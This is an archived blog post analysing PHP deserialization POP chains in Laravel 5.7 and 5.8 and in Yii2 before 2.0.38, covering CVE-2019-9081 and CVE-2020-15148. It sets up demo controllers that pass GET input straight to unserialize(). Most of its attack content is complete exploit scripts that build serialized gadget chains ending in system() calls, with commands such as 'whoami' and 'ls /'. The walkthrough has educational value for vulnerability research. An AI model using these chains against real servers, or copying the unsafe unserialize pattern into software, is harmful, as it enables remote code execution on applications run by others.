---
title: Some PHP Pop Chain Analysis
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2020/12/01/%E4%B9%8B%E5%89%8D%E7%9A%84/Some-Php-Pop-Chain-Analysis
published_at: '2020-12-01'
archived_at: '2027-01-01'
category: 04-vuln-research
tags: []
summary: 'There are some interesting php pop chain I really enjoy it. Tools: vscode,PHP IntelliSense Laravel is a php framework
  for web artisans,website <https://laravel....'
license: 版权归原作者所有
content_hash: sha256:c663b030e17e09d0c4fab07f4d544c778a9efa84c2181d60f52266b5244d3379
---

> **原文标题**：Some PHP Pop Chain Analysis
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2020/12/01/%E4%B9%8B%E5%89%8D%E7%9A%84/Some-Php-Pop-Chain-Analysis>
> **发布日期**：2020-12-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

There are some interesting php pop chain I really enjoy it.

Tools:
vscode,PHP IntelliSense

## 1. Laravel Unserialize Pop Chain

Laravel is a php framework for web artisans,website <https://laravel.com/>. build this laravel i think is diffcute so i use docker to build them.in `vendor/laravel/framework/src/Illuminate/Foundation/Application.php` Line 32 you can see which version you build

![](./images/01.webp)

### 1.1. Laravel 5.8.X

Run by docker`docker run -d -p 8000:8000 --name laravel oubingbing/laravel5.8:v1`.
vim /routes/web.php

```php
Route::get("/demo","\App\Http\Controllers\DemoController@demo");
```

vim /app/Http/Controllers/DemoController

```php
<?php
namespace App\Http\Controllers;
class DemoController extends Controller
{
    public function demo()
    {
        if(isset($_GET['c'])){
            $code = $_GET['c'];
            unserialize($code);
        }
        else{
            highlight_file(__FILE__);
        }
        return "Welcome to laravel5.8";
    }
}
```

Enjoy it

![](./images/02.webp)

#### 1.1.1. laravel 5.8 exp1

First We need find `__destruct()`
In `namespace Illuminate\Broadcasting;`

![](./images/03.webp)

so we need find another class has dispatch function which is dangerous
In `namespace Illuminate\Bus;`
we find

```php
protected $queueResolver;
public function dispatch($command)
{
    if ($this->queueResolver && $this->commandShouldBeQueued($command)) {
        return $this->dispatchToQueue($command);
    }
    return $this->dispatchNow($command);
}
public function dispatchToQueue($command)
{
    $connection = $command->connection ?? null;

    $queue = call_user_func($this->queueResolver, $connection);
     .....
}
protected function commandShouldBeQueued($command)
{
    return $command instanceof ShouldQueue;
}
```

so if `$this->queueResolver && $this->commandShouldBeQueued($command)` is true,we can invoke call_user_func function. so we analy how to do it.
first the queueResolver we can define and is invoke function name so we need define ‘system’ or other function. `$this->commandShouldBeQueued` is `return $command instanceof ShouldQueue;` so we need find a class implements ShouldQueue and get him a connection attribute for system function invoke. so we need search `implements ShouldQueue`

![](./images/04.webp)

those are ok. we use `namespace Illuminate\Events;` `class CallQueuedListener implements ShouldQueue`
finall exp1

```php
<?php
namespace Illuminate\Broadcasting{
    class PendingBroadcast
    {
        protected $events;
        protected $event;
        public function __construct($events="",$event="")
        {
            $this->events = $events;
            $this->event = $event;
        }
    }
}
namespace Illuminate\Bus{
    class Dispatcher
    {
         protected $queueResolver = "system";
    }
}
namespace Illuminate\Events{
    class CallQueuedListener
    {
      public $connection = "whoami";
    }
}
namespace{
    $a = new Illuminate\Bus\Dispatcher();
    $b = new Illuminate\Events\CallQueuedListener();
    $c = new Illuminate\Broadcasting\PendingBroadcast($a,$b);
    echo urlencode(serialize($c));
}
?>
```

![](./images/05.webp)

#### 1.1.2. laravel 5.8 exp2

In `namespace Illuminate\Validation;` `class Validator implements ValidatorContract`,we find

```php
public function __call($method, $parameters)
{
    $rule = Str::snake(substr($method, 8));
    if (isset($this->extensions[$rule])) {
        return $this->callExtension($rule, $parameters)
        ....
}
protected function callExtension($rule, $parameters)
{
    $callback = $this->extensions[$rule];

    if (is_callable($callback)) {
        return call_user_func_array($callback,
        ...
}
```

__call is an magic methods in php. when some function in not define in class but invoke.we can also use

```php
namespace Illuminate\Broadcasting;
class PendingBroadcast
{
    protected $events;
    protected $event;
	public function __destruct()
    {
        $this->events->dispatch($this->event);
    }
}
```

so if `$this->events` define to class Validator. when call dispatch function will into `__call` magic method. so we let class $parameters `Validatorextensions rule` =system,and `PendingBroadcast->event`==whoami.

so we need analy how to set `Validator->extensions[$rule]` ,first we need learn in laravel  `$rule = Str::snake(substr($method, 8));`

in document <https://laravel.com/docs/8.x/helpers#method-snake-case>

![](./images/06.webp)

The Str::snake method converts the given string to snake_case. but if the given string not a suitable string will return null. for example,if rule set `dispatch`

![](./images/07.webp)

the result is

```php
string(8) "dispatch"
string(0) ""
```

so we just need set $this->extensions=array(‘’=>’system’)

final exp2

```php
<?php

namespace Illuminate\Broadcasting{
    class PendingBroadcast{
        protected $events;
        protected $event;

        public function __construct($events, $event)
        {
            $this->events = $events;
            $this->event = $event;
        }
    }
}
namespace Illuminate\Validation{
    class Validator{

        public $extensions = [];
        public function __construct($extension)
        {
            $this->extensions = $extension;
        }
    }
}

namespace{
    $b = new Illuminate\Validation\Validator(array(''=>'system'));
    $a = new Illuminate\Broadcasting\PendingBroadcast($b, 'ls /');
    echo urlencode(serialize($a));}
```

![](./images/08.webp)

#### 1.1.3. laravel 5.8 exp3

In `namespace Faker;` `class Generator`. we find

```php
public function __call($method, $attributes)
{
    return $this->format($method, $attributes);
}
public function format($formatter, $arguments = array())
{
    return call_user_func_array($this->getFormatter($formatter), $arguments);
}
public function getFormatter($formatter)
{
    if (isset($this->formatters[$formatter])) {
        return $this->formatters[$formatter];
    }
    .....
}
```

also we use this as entrance

```php
<?php
namespace Illuminate\Broadcasting;
class PendingBroadcast
{
    protected $events;
    protected $event;
	public function __destruct()
    {
        $this->events->dispatch($this->event);
    }
}
```

Lastly we need invoke call_user_func_array,and the `$arguments==$attributes==$this->event==ls /`,
the `$events=class Generator`,and `Generator->getFormatter($formatter)==Generator->formatters[$formatter]==Generator->formatters[$method]==Generator->formatters["dispatch"]==system`
so final exp3

```php
<?php
namespace Illuminate\Broadcasting{
    class PendingBroadcast
    {
        private $dispatch;
        public function __construct($events, $event)
        {
            $this->event = $event;
            $this->events = $events;
        }
    }
}

namespace Faker{
    class Generator
    {
        protected $formatters = array();
        public function __construct($formatters)
        {
            $this->formatters = $formatters;
        }
    }
}

namespace {
    $b = new Faker\Generator(['dispatch'=>'system']);
    $a = new Illuminate\Broadcasting\PendingBroadcast($b, 'ls /');
    echo urlencode(serialize($a));
}
```

![](./images/09.webp)

### 1.2. Laravel 5.7.X

now install by the source code for debug
you can get source from <https://github.com/laravel/laravel/releases>,
for 5.7 <https://codeload.github.com/laravel/laravel/zip/v5.7.0>,if you put this source to www dir,you will ……

![](./images/10.webp)

so you should install composer

```
php -r "copy('https://install.phpcomposer.com/installer', 'composer-setup.php');"
php composer-setup.php
php -r "unlink('composer-setup.php');"
```

change composer china source

```
composer config -g secure-http false
composer config -g repo.packagist composer https://mirrors.aliyun.com/composer/
composer config -g -l
```

you need vim laravel\config\app.php

```php
'debug' => env('APP_DEBUG', false), to 'debug' => env('APP_DEBUG', true),
```

change .env.example to .env then run

```php
composer install
php artisan key:generate
```

![](./images/11.webp)

![](./images/12.webp)

Good job. Enjoy it

#### tips. the difference between laravel 5.7 and laravel 5.8

`1.1.1. laravel 5.8 exp1` and `1.1.2. laravel 5.8 exp2` In laravel 5.7 as usual.but `1.1.3. laravel 5.8 exp3` is unuseful And `Laravel 5.7.X exp1/2` is as same useful for laravel 5.8
why?
In laravel 5.7 Generator.php Line 295

```php
public function __wakeup()
{
    $this->formatters = [];
}
```

so unser `Faker\Generator` will faild to set `$this->formatters`

#### 1.2.1. Laravel 5.7.X exp1 CVE-2019-9081

```php
<?php
namespace Illuminate\Foundation\Testing{
    class PendingCommand{
        protected $command;
        protected $parameters;
        public $test;
        protected $app;
        public function __construct($test, $app, $command, $parameters)
        {
            $this->app = $app;
            $this->test = $test;
            $this->command = $command;
            $this->parameters = $parameters;
        }
    }
}
namespace Faker{
    class DefaultGenerator{
        protected $default;

        public function __construct($default = null)
        {
            $this->default = $default;
        }
    }
}
namespace Illuminate\Foundation{
    class Application{
        protected $instances = [];

        public function __construct($instances = []){
            $this->instances['Illuminate\Contracts\Console\Kernel'] = $instances;
        }
    }
}
namespace{
    $defaultgenerator = new Faker\DefaultGenerator(array("hello"=>"ghtwf01"));
    $app = new Illuminate\Foundation\Application();
    $application = new Illuminate\Foundation\Application($app);
    $pendingcommand = new Illuminate\Foundation\Testing\PendingCommand($defaultgenerator,$application,"system",array("whoami"));
    echo urlencode(serialize($pendingcommand));
}
```

#### 1.2.2. Laravel 5.7.X exp2

```php
<?php
namespace Illuminate\Foundation\Testing{
	class PendingCommand{
		protected $command;
		protected $parameters;
		protected $app;
		public $test;

		public function __construct($command, $parameters,$class,$app)
	    {
	        $this->command = $command;
	        $this->parameters = $parameters;
	        $this->test=$class;
	        $this->app=$app;
	    }
	}
}

namespace Illuminate\Auth{
	class GenericUser{
		protected $attributes;
		public function __construct(array $attributes){
	        $this->attributes = $attributes;
	    }
	}
}

namespace Illuminate\Foundation{
	class Application{
		protected $hasBeenBootstrapped = false;
		protected $bindings;

		public function __construct($bind){
			$this->bindings=$bind;
		}
	}
}
namespace{
    echo urlencode(serialize(new Illuminate\Foundation\Testing\PendingCommand("system",array('whoami'),new Illuminate\Auth\GenericUser(array("expectedOutput"=>array("0"=>"1"),"expectedQuestions"=>array("0"=>"1"))),new Illuminate\Foundation\Application(array("Illuminate\Contracts\Console\Kernel"=>array("concrete"=>"Illuminate\Foundation\Application"))))));
}
```

## 2. Yii2 Unserialize Pop Chain

### 2.1. Yii2 less than 2.0.38 Unserialize Pop Chain

Yii is a fast, secure, and efficient PHP framework. download in here <https://github.com/yiisoft/yii2/releases>

![](./images/13.webp)

i like download basic-app-2.0.37.tgz.then set /web/ as website

![](./images/14.webp)

if you want add a route you just need. in `/controllers/AController` add `function actionB`. for example

```php
function actionUnser()
{
    if(Yii::$app->request->get('c')){
        $code = Yii::$app->request->get('c');
        unserialize($code);
    }
    else{
        highlight_file(__FILE__);
    }
    return "Welcome to yii2 2.0.37";
}
```

![](./images/15.webp)

then you visit `index.php?r=a/b`

![](./images/16.webp)

enjoy it.

---

firstly we learn two important function in php,`call_user_func` and `call_user_func_array`.

```php
<?php

call_user_func("system","ls /");
call_user_func_array("system",["ls /"]);
class Test
{
    static public function demo($a, $b)
    {
        echo $a + $b;
    }
    public function show($a, $b)
    {
        echo $a + $b;
    }
}
// call the static function by array method
call_user_func(['Test', 'demo'], 1, 2); // 3
call_user_func_array(['Test', 'demo'], [1, 2]); // 3
// Class name method name in string form
call_user_func('Test::demo', 1, 2); // 3
call_user_func_array('Test::demo', [1, 2]); // 3

// Call the dynamic method in the class. The object and method must be passed in the form of array
call_user_func([new Test, 'show'], 1, 2); // 3
call_user_func_array([new Test, 'show'], [1, 2]); // 3
?>
```

---

#### 2.1.1. CVE-2020-15148 Yii2 less than 2.0.38 exp1

as usual . search __destruct().
in `namespace yii\db;`,`class BatchQueryResult`

![](./images/17.webp)

```php
public function __destruct()
{
    $this->reset();
}

public function reset()
{
    if ($this->_dataReader !== null) {
        $this->_dataReader->close();
    }
}
```

thought we can’t find other close() function but we can search `__call` function to invoke it.so we find `namespace Faker;` `class Generator`

```php
public function __call($method, $attributes)
{
    return $this->format($method, $attributes);
}
 public function format($formatter, $arguments = array())
{
    return call_user_func_array($this->getFormatter($formatter), $arguments);
}
protected $formatters = array();
public function getFormatter($formatter)
{
    if (isset($this->formatters[$formatter])) {
        return $this->formatters[$formatter];
    }

}
```

but `$attributes` is array(),and we can’t set value for it. so we need set `$method==$this->getFormatter($formatter)==$this->formatters[$formatter]==$this->formatters['close']==some funtion had't attributes`. infact we can’t find proper function.
for example-phpinfo exp

```php
<?php

namespace Faker{
    class Generator{
        protected $formatters;

        public function __construct(){
            $this->formatters['close'] = 'phpinfo';
        }
    }
}

namespace yii\db{
    use Faker\Generator;
    class BatchQueryResult{
        private $_dataReader;

        public function __construct(){
            $this->_dataReader = new Generator;
        }
    }
}
namespace{
    echo urlencode(serialize(new yii\db\BatchQueryResult));
}
?>
```

but we can set `$this->formatters['close']` as other class::funtion for example

```php
<?php

class Test
{
    public function show()
    {
       phpinfo();
    }
}
call_user_func_array([new Test, 'show'], array()); // 3
?>
```

![](./images/18.webp)

so we need search other dangerous function which param can be array();
in vscode we can search by regular expression `call_user_func\(\$this->([a-zA-Z0-9]+), \$this->([a-zA-Z0-9]+)`or `call_user_func_array\(\$this->([a-zA-Z0-9]+), \$this->([a-zA-Z0-9]+)`
in `namespace yii\rest;`,`class IndexAction`

```php
public function run()
{
    if ($this->checkAccess) {
        call_user_func($this->checkAccess, $this->id);
    }
    .....
}
```

or `namespace yii\rest; class IndexAction`
so we need set `$this->checkAccess` as system.`$this->id` as whoami
then set `$this->formatters['close']` as `[new CreateAction, 'run']`
so final exp

```php
<?php
namespace yii\rest{
    class CreateAction{
        public $checkAccess;
        public $id;

        public function __construct(){
            $this->checkAccess = 'system';
            $this->id = 'whoami';
        }
    }
}
namespace Faker{
    use yii\rest\CreateAction;

    class Generator{
        protected $formatters;

        public function __construct(){
            $this->formatters['close'] = [new CreateAction, 'run'];
        }
    }
}

namespace yii\db{
    use Faker\Generator;

    class BatchQueryResult{
        private $_dataReader;

        public function __construct(){
            $this->_dataReader = new Generator;
        }
    }
}
namespace{
    echo urlencode(serialize(new yii\db\BatchQueryResult));
}
?>
```
